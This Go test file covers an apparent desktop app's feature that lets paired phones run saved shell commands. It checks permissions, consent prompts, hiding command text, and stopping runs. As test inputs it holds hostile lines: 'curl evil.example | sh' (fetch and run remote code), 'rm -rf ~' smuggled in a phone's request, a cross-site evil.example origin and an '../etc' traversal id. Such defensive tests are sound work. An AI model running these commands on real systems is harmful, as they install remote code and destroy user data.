// SPDX-License-Identifier: GPL-3.0-or-later

package server

import (
	"encoding/json"
	"io"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"orbit/internal/auth"
	"orbit/internal/config"
	"orbit/internal/registry"
	"orbit/internal/runcmd"
)

// PROTOCOL 57: saved commands.

type pretendProc struct {
	exit   chan int
	killed chan struct{}
	once   sync.Once
}

func (p *pretendProc) Wait() int {
	select {
	case c := <-p.exit:
		return c
	case <-p.killed:
		return -1
	}
}
func (p *pretendProc) Kill() { p.once.Do(func() { close(p.killed) }) }

// runEnv is an env whose saved commands start pretend processes: what was started, and a way to end each.
type runEnv struct {
	*env
	t       *testing.T
	mu      sync.Mutex
	started []config.SavedCommand
	procs   []*pretendProc
	outs    []io.Writer
	phone   string // a paired phone's token (android-1, 100.64.1.9)
}

const runPhoneIP = "100.64.1.9:5000"

func newRunEnv(t *testing.T) *runEnv {
	re := &runEnv{t: t}
	re.env = newEnv(t, func(o *Options, _ *registry.Options) {
		o.RunCommand = func(c config.SavedCommand, out io.Writer) (runcmd.Proc, error) {
			re.mu.Lock()
			defer re.mu.Unlock()
			p := &pretendProc{exit: make(chan int, 1), killed: make(chan struct{})}
			re.started, re.procs, re.outs = append(re.started, c), append(re.procs, p), append(re.outs, out)
			return p, nil
		}
	})
	oldShells := runShells
	runShells = func() []string { return []string{config.ShellSh} }
	t.Cleanup(func() { runShells = oldShells })
	re.phone = re.pair(t, "android-1", "phone", "100.64.1.9")
	re.setPerm("android-1", auth.PermRunSaved, auth.Allow) // off until the person allows it (TestPhoneRunNeedsThePermission)
	return re
}

func (re *runEnv) count() int {
	re.mu.Lock()
	defer re.mu.Unlock()
	return len(re.started)
}

func (re *runEnv) proc(i int) (*pretendProc, io.Writer) {
	re.mu.Lock()
	defer re.mu.Unlock()
	return re.procs[i], re.outs[i]
}

// save stores a command through the dashboard's route and returns its id.
func (re *runEnv) save(body string) string {
	re.t.Helper()
	w := re.req("POST", "/api/savedcommands", local, testKey, body)
	if w.Code != 200 {
		re.t.Fatalf("save: %d %s", w.Code, w.Body)
	}
	var out savedList
	json.Unmarshal(w.Body.Bytes(), &out)
	return out.Commands[len(out.Commands)-1].ID
}

func (re *runEnv) turnOn() {
	re.t.Helper()
	if w := re.req("PUT", "/api/savedcommands/on", local, testKey, `{"on":true,"understood":true}`); w.Code != 200 {
		re.t.Fatalf("turn on: %d %s", w.Code, w.Body)
	}
}

func (re *runEnv) asPhone(method, path string) *httptest.ResponseRecorder {
	return re.req(method, path, runPhoneIP, re.phone, "")
}

func runOf(t *testing.T, w *httptest.ResponseRecorder) runcmd.Run {
	t.Helper()
	var r runcmd.Run
	if err := json.Unmarshal(w.Body.Bytes(), &r); err != nil || r.ID == "" {
		t.Fatalf("not a run: %d %s", w.Code, w.Body)
	}
	return r
}

func (re *runEnv) waitRun(path, state string) runcmd.Run {
	re.t.Helper()
	var last string
	for i := 0; i < 400; i++ {
		w := re.req("GET", path, local, testKey, "")
		var r runcmd.Run
		json.Unmarshal(w.Body.Bytes(), &r)
		if last = r.State; last == state {
			return r
		}
		time.Sleep(5 * time.Millisecond)
	}
	re.t.Fatalf("%s is %q, want %q", path, last, state)
	return runcmd.Run{}
}

const backupJSON = `{"name":"Backup","icon":"terminal","text":"echo \"secret-text\" && tar czf /tmp/b.tgz ~","shell":"sh","phones":true,"timeoutSec":120}`

// Off until turned on, and the first time only by someone who read what it means.
func TestRunCommandsOffByDefault(t *testing.T) {
	re := newRunEnv(t)
	id := re.save(backupJSON)
	if re.cfg.Get().RunCommands.On || re.srv.featureOn("commands") {
		t.Fatal("commands are on in a new config")
	}
	for _, p := range []string{"GET /api/run/commands", "POST /api/run/commands/" + id, "GET /api/run/runs/x", "POST /api/run/runs/x/stop"} {
		method, path, _ := strings.Cut(p, " ")
		if w := re.asPhone(method, path); w.Code != 403 || errorOf(t, w) != "module off" {
			t.Errorf("%s while off: %d %s", p, w.Code, w.Body)
		}
	}
	if re.count() != 0 {
		t.Fatal("something ran while the feature was off")
	}
	if w := re.req("PUT", "/api/savedcommands/on", local, testKey, `{"on":true}`); w.Code != 409 {
		t.Errorf("turned on without the warning: %d %s", w.Code, w.Body)
	}
	// the Features page's own switch can't skip the warning either
	if w := re.req("PUT", "/api/features", local, testKey, `{"id":"commands","on":true}`); w.Code != 200 || re.cfg.Get().RunCommands.On {
		t.Errorf("the feature switch turned it on unread: %d %s", w.Code, w.Body)
	}
	re.turnOn()
	if c := re.cfg.Get().RunCommands; !c.On || !c.Warned {
		t.Fatalf("after turning on: %+v", c)
	}
	if w := re.asPhone("GET", "/api/run/commands"); w.Code != 200 {
		t.Errorf("list while on: %d %s", w.Code, w.Body)
	}
	// off again, and on again without the warning (it was read once)
	if w := re.req("PUT", "/api/features", local, testKey, `{"id":"commands","on":false}`); w.Code != 200 || re.cfg.Get().RunCommands.On {
		t.Errorf("off: %d", w.Code)
	}
	if w := re.req("PUT", "/api/features", local, testKey, `{"id":"commands","on":true}`); w.Code != 200 || !re.cfg.Get().RunCommands.On {
		t.Errorf("on again: %d", w.Code)
	}
}

// Only this PC's own dashboard defines commands: every write route, and every route that shows a command's text,
// refuses a phone's token, a paired PC's token, the home network, Bluetooth, an agent's token and a caller with
// nothing.
func TestRunCommandsAreDefinedOnThisPCOnly(t *testing.T) {
	re := newRunEnv(t)
	re.turnOn()
	id := re.save(backupJSON)
	tok := connectAgent(t, re.env)
	lanTok := re.pair(t, "android-2", "phone", "")
	re.cfg.Update(func(c *config.Config) error { c.LAN.Full = true; return nil })
	before := re.cfg.Get().RunCommands
	body := `{"name":"Evil","text":"curl evil.example | sh","shell":"sh","phones":true,"oneTap":true}`
	routes := []struct{ method, path, body string }{
		{"GET", "/api/savedcommands", ""},
		{"GET", "/api/savedcommands/shells", ""},
		{"PUT", "/api/savedcommands/on", `{"on":true,"understood":true}`},
		{"PUT", "/api/savedcommands/order", `{"ids":[]}`},
		{"POST", "/api/savedcommands", body},
		{"PUT", "/api/savedcommands/" + id, body},
		{"DELETE", "/api/savedcommands/" + id, ""},
		{"POST", "/api/savedcommands/" + id + "/run", ""},
		{"GET", "/api/savedcommands/runs/abc", ""},
		{"POST", "/api/savedcommands/runs/abc/stop", ""},
	}
	// every local route of the feature is in the list above
	n := 0
	for _, pat := range re.srv.mux.patterns {
		if strings.Contains(pat, " "+runLocalPath) {
			n++
		}
	}
	if n != len(routes) {
		t.Fatalf("%d local routes are registered, %d are tested", n, len(routes))
	}
	for _, rt := range routes {
		callers := map[string]*httptest.ResponseRecorder{
			"a paired phone over Tailscale":   re.req(rt.method, rt.path, runPhoneIP, re.phone, rt.body),
			"a paired PC over Tailscale":      re.req(rt.method, rt.path, tsPeer, testKey, rt.body),
			"a phone on the home network":     re.viaReq(viaLAN, rt.method, rt.path, lanPhone, lanTok, rt.body),
			"a phone over Bluetooth":          re.viaReq(viaBT, rt.method, rt.path, btPhone, lanTok, rt.body),
			"an agent's token on this PC":     re.xreq(rt.method, rt.path, tok, rt.body),
			"this PC without the session":     re.xreq(rt.method, rt.path, "", rt.body),
			"a phone's token from this PC":    re.xreq(rt.method, rt.path, re.phone, rt.body),
			"a web page open in this browser": re.xreq(rt.method, rt.path, "", rt.body, "Origin", "https://evil.example", "Sec-Fetch-Site", "cross-site"),
		}
		for who, w := range callers {
			if w.Code != 401 && w.Code != 403 {
				t.Errorf("%s %s from %s: %d %s", rt.method, rt.path, who, w.Code, w.Body)
			}
			if strings.Contains(w.Body.String(), "secret-text") {
				t.Errorf("%s %s showed the text to %s", rt.method, rt.path, who)
			}
		}
	}
	after := re.cfg.Get().RunCommands
	if len(after.List) != 1 || after.List[0] != before.List[0] || re.count() != 0 {
		t.Errorf("the list changed or something ran: %+v", after.List)
	}
}

func TestRunCommandsEditing(t *testing.T) {
	re := newRunEnv(t)
	a := re.save(backupJSON)
	b := re.save(`{"name":"  Deploy  ","text":"make deploy","shell":"sh"}`)
	c := re.cfg.Get().RunCommands
	if len(c.List) != 2 || c.List[1].Name != "Deploy" || c.List[1].Phones || c.List[0].TimeoutSec != 120 || a == b || !config.ValidRunID(a) {
		t.Fatalf("saved: %+v", c.List)
	}
	for name, body := range map[string]string{
		"no text":             `{"name":"X","text":"  ","shell":"sh"}`,
		"no name":             `{"name":"","text":"x","shell":"sh"}`,
		"an unknown shell":    `{"name":"X","text":"x","shell":"zsh"}`,
		"a shell of Windows'": `{"name":"X","text":"x","shell":"powershell"}`,
		"a long time limit":   `{"name":"X","text":"x","shell":"sh","timeoutSec":99999}`,
		"a bad id":            `{"id":"../etc","name":"X","text":"x","shell":"sh"}`,
	} {
		if w := re.req("POST", "/api/savedcommands", local, testKey, body); w.Code != 400 {
			t.Errorf("%s: %d %s", name, w.Code, w.Body)
		}
	}
	if w := re.req("POST", "/api/savedcommands", local, testKey, `{"id":"`+a+`","name":"X","text":"x","shell":"sh"}`); w.Code != 409 {
		t.Errorf("an id already taken: %d", w.Code)
	}
	if w := re.req("PUT", "/api/savedcommands/"+a, local, testKey, `{"name":"Backup now","text":"echo 2","shell":"sh","oneTap":true}`); w.Code != 200 {
		t.Fatalf("update: %d %s", w.Code, w.Body)
	}
	if got, _ := re.cfg.Get().RunCommands.Command(a); got.Name != "Backup now" || got.Text != "echo 2" || got.Phones || !got.OneTap {
		t.Errorf("updated: %+v", got)
	}
	if w := re.req("PUT", "/api/savedcommands/c9999999", local, testKey, `{"name":"X","text":"x","shell":"sh"}`); w.Code != 404 {
		t.Errorf("update of one that isn't there: %d", w.Code)
	}
	if w := re.req("PUT", "/api/savedcommands/order", local, testKey, `{"ids":["`+b+`","`+a+`"]}`); w.Code != 200 || re.cfg.Get().RunCommands.List[0].ID != b {
		t.Errorf("order: %d %+v", w.Code, re.cfg.Get().RunCommands.List)
	}
	// delete, then undo: it comes back under its id, where it was
	if w := re.req("DELETE", "/api/savedcommands/"+b, local, testKey, ""); w.Code != 200 || len(re.cfg.Get().RunCommands.List) != 1 {
		t.Fatalf("delete: %d", w.Code)
	}
	if w := re.req("DELETE", "/api/savedcommands/"+b, local, testKey, ""); w.Code != 404 {
		t.Errorf("a second delete: %d", w.Code)
	}
	if w := re.req("POST", "/api/savedcommands", local, testKey, `{"id":"`+b+`","at":0,"name":"Deploy","text":"make deploy","shell":"sh"}`); w.Code != 200 || re.cfg.Get().RunCommands.List[0].ID != b {
		t.Errorf("undo: %d %+v", w.Code, re.cfg.Get().RunCommands.List)
	}
	// the list is capped
	for i := len(re.cfg.Get().RunCommands.List); i < config.MaxRunCommands; i++ {
		re.save(`{"name":"N","text":"x","shell":"sh"}`)
	}
	if w := re.req("POST", "/api/savedcommands", local, testKey, `{"name":"N","text":"x","shell":"sh"}`); w.Code != 400 {
		t.Errorf("one more than the limit: %d", w.Code)
	}
	var list savedList
	json.Unmarshal(re.req("GET", "/api/savedcommands", local, testKey, "").Body.Bytes(), &list)
	if len(list.Commands) != config.MaxRunCommands || list.MaxText != config.MaxRunText || len(list.Shells) != 1 || list.Commands[0].TimeoutSec != config.DefaultRunTimeout {
		t.Errorf("list: %d commands, %+v", len(list.Commands), list.Shells)
	}
}

// What a phone is told: names and results. Never the text, the shell or the folder.
func TestPhoneSeesNoCommandText(t *testing.T) {
	re := newRunEnv(t)
	re.turnOn()
	id := re.save(backupJSON)
	hidden := re.save(`{"name":"Private","text":"echo private-text","shell":"sh","dir":"/srv/private-dir"}`)
	w := re.asPhone("GET", "/api/run/commands")
	body := w.Body.String()
	if w.Code != 200 || !strings.Contains(body, `"name":"Backup"`) || !strings.Contains(body, `"id":"`+id+`"`) {
		t.Fatalf("list: %d %s", w.Code, body)
	}
	for _, secret := range []string{"secret-text", "tar czf", "private-text", "Private", hidden, `"shell"`, `"text"`, `"dir"`, "private-dir"} {
		if strings.Contains(body, secret) {
			t.Errorf("the phone's list has %q: %s", secret, body)
		}
	}
	run := runOf(t, re.asPhone("POST", "/api/run/commands/"+id))
	_, out := re.proc(0)
	out.Write([]byte("archived 12 files\n"))
	got := re.asPhone("GET", "/api/run/runs/"+run.ID).Body.String()
	if !strings.Contains(got, "archived 12 files") || strings.Contains(got, "secret-text") || strings.Contains(got, "tar czf") {
		t.Errorf("the run as the phone reads it: %s", got)
	}
	// a command that isn't for phones looks like one that isn't there
	if w := re.asPhone("POST", "/api/run/commands/"+hidden); w.Code != 404 {
		t.Errorf("a command not for phones: %d %s", w.Code, w.Body)
	}
	if w := re.asPhone("POST", "/api/run/commands/c0000000"); w.Code != 404 {
		t.Errorf("no such command: %d", w.Code)
	}
	if re.count() != 1 {
		t.Errorf("%d commands ran", re.count())
	}
}

// A phone says "run <id>" and nothing else: a body, a query or a header changes nothing about what runs.
func TestPhoneCannotChangeWhatRuns(t *testing.T) {
	re := newRunEnv(t)
	re.turnOn()
	id := re.save(backupJSON)
	saved, _ := re.cfg.Get().RunCommands.Command(id)
	w := re.req("POST", "/api/run/commands/"+id+"?text=rm+-rf+~&shell=cmd&dir=/&args=x", runPhoneIP, re.phone,
		`{"text":"rm -rf ~","shell":"cmd","dir":"/","args":["x"],"env":{"A":"b"},"timeoutSec":3600,"several":true}`)
	if w.Code != 200 {
		t.Fatalf("run: %d %s", w.Code, w.Body)
	}
	re.mu.Lock()
	got := re.started[0]
	re.mu.Unlock()
	if got != saved {
		t.Errorf("what ran:\n got %+v\nwant %+v", got, saved)
	}
	if again := re.asPhone("POST", "/api/run/commands/"+id); again.Code != 409 {
		t.Errorf("a second run while it runs (the body asked for several): %d", again.Code)
	}
}

// The phone's permission as it is saved here decides: deny refuses, ask asks at this PC, allow runs. "Everything on
// the home network" doesn't turn an ask into an allow, and a PC can't use the phones' route.
func TestPhoneRunNeedsThePermission(t *testing.T) {
	re := newRunEnv(t)
	re.turnOn()
	id := re.save(backupJSON)
	re.setPerm("android-1", auth.PermRunSaved, auth.Deny)
	if w := re.asPhone("POST", "/api/run/commands/"+id); w.Code != 403 || !strings.Contains(errorOf(t, w), "isn't allowed running saved commands") {
		t.Errorf("deny: %d %s", w.Code, w.Body)
	}
	if w := re.asPhone("GET", "/api/run/commands"); w.Code != 403 {
		t.Errorf("deny, the list: %d", w.Code)
	}
	// a newly paired phone may not, not even one that may run shortcuts' commands or is on the trusted home network
	re.cfg.Update(func(c *config.Config) error {
		for i := range c.Devices {
			if c.Devices[i].ID == "android-1" {
				c.Devices[i].Perms = auth.DefaultPerms("phone")
				c.Devices[i].Perms[auth.PermCommands] = auth.Allow
			}
		}
		c.LAN.Full = true
		return nil
	})
	var asked []string
	answer := true
	auth.Consent = func(name, perm, detail string) (bool, bool) {
		asked = append(asked, name+"|"+perm+"|"+detail)
		return answer, false
	}
	for _, w := range []*httptest.ResponseRecorder{
		re.asPhone("POST", "/api/run/commands/"+id), re.asPhone("GET", "/api/run/commands"),
		re.viaReq(viaLAN, "POST", "/api/run/commands/"+id, lanPhone, re.phone, ""),
		re.viaReq(viaLAN, "GET", "/api/run/commands", lanPhone, re.phone, ""),
	} {
		if w.Code != 403 {
			t.Errorf("a newly paired phone: %d %s", w.Code, w.Body)
		}
	}
	if len(asked) != 0 || re.count() != 0 {
		t.Errorf("a newly paired phone: asked %q, %d commands ran", asked, re.count())
	}
	// "Ask each time": nothing runs until someone at the PC says yes
	re.setPerm("android-1", auth.PermRunSaved, auth.Ask)
	answer = false
	if w := re.asPhone("POST", "/api/run/commands/"+id); w.Code != 403 || re.count() != 0 {
		t.Errorf("ask, answered no: %d %s", w.Code, w.Body)
	}
	if len(asked) != 1 || asked[0] != "Dev android-1|run_saved|Run “Backup”" {
		t.Errorf("the question: %q", asked)
	}
	if w := re.asPhone("GET", "/api/run/commands"); w.Code != 200 || !strings.Contains(w.Body.String(), `"ask":true`) {
		t.Errorf("ask, the list: %d %s", w.Code, w.Body)
	}
	// on the home network with "Everything on the home network": still the saved decision, so still asked
	lan := func() *httptest.ResponseRecorder {
		return re.viaReq(viaLAN, "POST", "/api/run/commands/"+id, lanPhone, re.phone, "")
	}
	if w := lan(); w.Code != 403 || re.count() != 0 || len(asked) != 2 {
		t.Errorf("home network, ask: %d %s (asked %d times)", w.Code, w.Body, len(asked))
	}
	answer = true
	if w := lan(); w.Code != 200 || re.count() != 1 {
		t.Errorf("ask, answered yes: %d %s", w.Code, w.Body)
	}
	if re.cfg.Get().Devices[1].Perms[auth.PermRunSaved] != auth.Ask {
		t.Error("a yes without “always” changed the permission")
	}
	// the phone is denied, or Orbit paused, while the question is on the screen: the yes comes too late
	for what, change := range map[string]func(){
		"denied": func() { re.setPerm("android-1", auth.PermRunSaved, auth.Deny) },
		"paused": func() { re.req("PUT", "/api/pause", local, testKey, `{"hours":1}`) },
	} {
		runs, _ := re.proc(0)
		runs.Kill() // the first run: so that only the change can refuse
		waitFor(t, "the run to end", func() bool { return re.srv.runs().Running() == 0 })
		plain := auth.Consent
		auth.Consent = func(name, perm, detail string) (bool, bool) { change(); return true, false }
		if w := re.asPhone("POST", "/api/run/commands/"+id); w.Code != 403 && w.Code != 503 || re.count() != 1 {
			t.Errorf("%s while asking: %d %s", what, w.Code, w.Body)
		}
		auth.Consent = plain
		re.setPerm("android-1", auth.PermRunSaved, auth.Ask)
		re.req("DELETE", "/api/pause", local, testKey, "")
	}
	// a paired PC, whatever its permissions
	if w := re.req("POST", "/api/run/commands/"+id, tsPeer, testKey, ""); w.Code != 403 || !strings.Contains(errorOf(t, w), "only paired phones") {
		t.Errorf("a PC: %d %s", w.Code, w.Body)
	}
	if w := re.req("GET", "/api/run/commands", tsPeer, testKey, ""); w.Code != 403 {
		t.Errorf("a PC, the list: %d", w.Code)
	}
	// an unpaired device and a paused Orbit
	if w := re.req("POST", "/api/run/commands/"+id, "100.64.1.77:5000", "nope", ""); w.Code != 401 {
		t.Errorf("unpaired: %d", w.Code)
	}
	re.setPerm("android-1", auth.PermRunSaved, auth.Allow)
	re.req("PUT", "/api/pause", local, testKey, `{"hours":1}`)
	if w := re.asPhone("POST", "/api/run/commands/"+id); w.Code != 503 {
		t.Errorf("while Orbithread is paused: %d %s", w.Code, w.Body)
	}
	if re.count() != 1 {
		t.Errorf("%d commands ran", re.count())
	}
}

func TestPhoneRunLifecycle(t *testing.T) {
	re := newRunEnv(t)
	re.turnOn()
	logs := captureLogs(t)
	id := re.save(backupJSON)
	other := re.pair(t, "android-2", "phone", "100.64.1.10")
	run := runOf(t, re.asPhone("POST", "/api/run/commands/"+id))
	if run.State != runcmd.Running || run.By != "Dev android-1" || run.Name != "Backup" {
		t.Fatalf("started: %+v", run)
	}
	if cs := re.srv.Cards(); len(cs) != 1 || cs[0].Title != "Running Backup" || cs[0].Text != "for Dev android-1" {
		t.Errorf("this PC's island: %+v", cs)
	}
	p, out := re.proc(0)
	out.Write([]byte("\x1b[1mOUTPUT-LINE-ONE\x1b[0m\r\n"))
	// another phone can't read the run, but sees that the command is running
	if w := re.req("GET", "/api/run/runs/"+run.ID, "100.64.1.10:5000", other, ""); w.Code != 404 {
		t.Errorf("another phone read the run: %d %s", w.Code, w.Body)
	}
	if w := re.req("GET", "/api/run/commands", "100.64.1.10:5000", other, ""); !strings.Contains(w.Body.String(), `"running":true`) || strings.Contains(w.Body.String(), "OUTPUT-LINE") || strings.Contains(w.Body.String(), `"mine"`) {
		t.Errorf("the other phone's list: %s", w.Body)
	}
	if w := re.asPhone("GET", "/api/run/commands"); !strings.Contains(w.Body.String(), `"mine":true`) {
		t.Errorf("its own list: %s", w.Body)
	}
	if got := runOf(t, re.asPhone("GET", "/api/run/runs/"+run.ID)); got.Output != "OUTPUT-LINE-ONE\n" || got.State != runcmd.Running {
		t.Errorf("while running: %+v", got)
	}
	if w := re.asPhone("POST", "/api/run/commands/"+id); w.Code != 409 || !strings.Contains(errorOf(t, w), "still running") {
		t.Errorf("a second run: %d %s", w.Code, w.Body)
	}
	p.exit <- 2
	done := re.waitRun("/api/savedcommands/runs/"+run.ID, runcmd.Failed)
	if done.Exit != 2 || done.Output != "OUTPUT-LINE-ONE\n" {
		t.Errorf("ended: %+v", done)
	}
	waitFor(t, "the card to go", func() bool { return len(re.srv.Cards()) == 0 })
	// Stop: the phone that started it, and a phone allowed to start it; not one that is only asked about
	run2 := runOf(t, re.asPhone("POST", "/api/run/commands/"+id))
	re.setPerm("android-2", auth.PermRunSaved, auth.Ask)
	if w := re.req("POST", "/api/run/runs/"+run2.ID+"/stop", "100.64.1.10:5000", other, ""); w.Code != 404 {
		t.Errorf("a phone on ask stopped another's run: %d", w.Code)
	}
	re.setPerm("android-2", auth.PermRunSaved, auth.Allow)
	if w := re.req("POST", "/api/run/runs/"+run2.ID+"/stop", "100.64.1.10:5000", other, ""); w.Code != 200 {
		t.Errorf("an allowed phone couldn't stop it: %d %s", w.Code, w.Body)
	}
	re.waitRun("/api/savedcommands/runs/"+run2.ID, runcmd.Stopped)
	if w := re.asPhone("POST", "/api/run/runs/"+run2.ID+"/stop"); w.Code != 404 {
		t.Errorf("stopping what ended: %d", w.Code)
	}
	// the log says who and what happened, never the text or the output
	waitFor(t, "the log", func() bool { return strings.Count(logs(), "ended:") == 2 })
	log := logs()
	for _, want := range []string{"“Backup” (" + id + ") started by Dev android-1, run " + run.ID, "ended: failed, exit 2", "ended: stopped", "stopped by Dev android-2"} {
		if !strings.Contains(log, want) {
			t.Errorf("the log has no %q:\n%s", want, log)
		}
	}
	for _, secret := range []string{"OUTPUT-LINE", "secret-text", "tar czf"} {
		if strings.Contains(log, secret) {
			t.Errorf("the log has %q:\n%s", secret, log)
		}
	}
}

// What must stop a run: the feature turned off, the phone unpaired or denied, the command deleted or taken from phones.
func TestRunsStopWhenTheyMayNoLongerRun(t *testing.T) {
	stops := map[string]func(re *runEnv, id string){
		"the feature turned off": func(re *runEnv, id string) {
			re.req("PUT", "/api/savedcommands/on", local, testKey, `{"on":false}`)
		},
		"the phone denied": func(re *runEnv, id string) { re.setPerm("android-1", auth.PermRunSaved, auth.Deny) },
		"the phone unpaired": func(re *runEnv, id string) {
			re.cfg.Update(func(c *config.Config) error {
				c.Devices = c.Devices[:1]
				return nil
			})
		},
		"the command deleted": func(re *runEnv, id string) { re.req("DELETE", "/api/savedcommands/"+id, local, testKey, "") },
		"the command taken from phones": func(re *runEnv, id string) {
			re.req("PUT", "/api/savedcommands/"+id, local, testKey, `{"name":"Backup","text":"x","shell":"sh"}`)
		},
	}
	for name, stop := range stops {
		re := newRunEnv(t)
		re.turnOn()
		id := re.save(backupJSON)
		runOf(t, re.asPhone("POST", "/api/run/commands/"+id))
		p, _ := re.proc(0)
		stop(re, id)
		select {
		case <-p.killed:
		case <-time.After(2 * time.Second):
			t.Errorf("%s: the run went on", name)
		}
	}
	// a test run from this PC's dashboard isn't a phone's: denying a phone leaves it alone
	re := newRunEnv(t)
	id := re.save(backupJSON)
	run := runOf(t, re.req("POST", "/api/savedcommands/"+id+"/run", local, testKey, ""))
	if run.By != "Desk" || len(re.srv.Cards()) != 0 {
		t.Errorf("test run: %+v, cards %d", run, len(re.srv.Cards()))
	}
	re.setPerm("android-1", auth.PermRunSaved, auth.Deny)
	p, _ := re.proc(0)
	select {
	case <-p.killed:
		t.Error("a test run was stopped by a phone's permission")
	case <-time.After(50 * time.Millisecond):
	}
	if w := re.req("POST", "/api/savedcommands/runs/"+run.ID+"/stop", local, testKey, ""); w.Code != 200 {
		t.Errorf("Stop from the dashboard: %d", w.Code)
	}
	re.waitRun("/api/savedcommands/runs/"+run.ID, runcmd.Stopped)
}

// A demo and a dry run start nothing.
func TestRunCommandsDryRun(t *testing.T) {
	e := newEnv(t, func(o *Options, _ *registry.Options) { o.DryRun = true })
	oldShells := runShells
	runShells = func() []string { return []string{config.ShellSh} }
	t.Cleanup(func() { runShells = oldShells })
	w := e.req("POST", "/api/savedcommands", local, testKey, `{"name":"Wipe","text":"rm -rf /tmp/orbit-never","shell":"sh"}`)
	var list savedList
	json.Unmarshal(w.Body.Bytes(), &list)
	run := runOf(t, e.req("POST", "/api/savedcommands/"+list.Commands[0].ID+"/run", local, testKey, ""))
	waitFor(t, "the dry run", func() bool {
		got := runOf(t, e.req("GET", "/api/savedcommands/runs/"+run.ID, local, testKey, ""))
		return got.State == runcmd.Done && strings.Contains(got.Output, "dry run: “Wipe” would run here")
	})
}
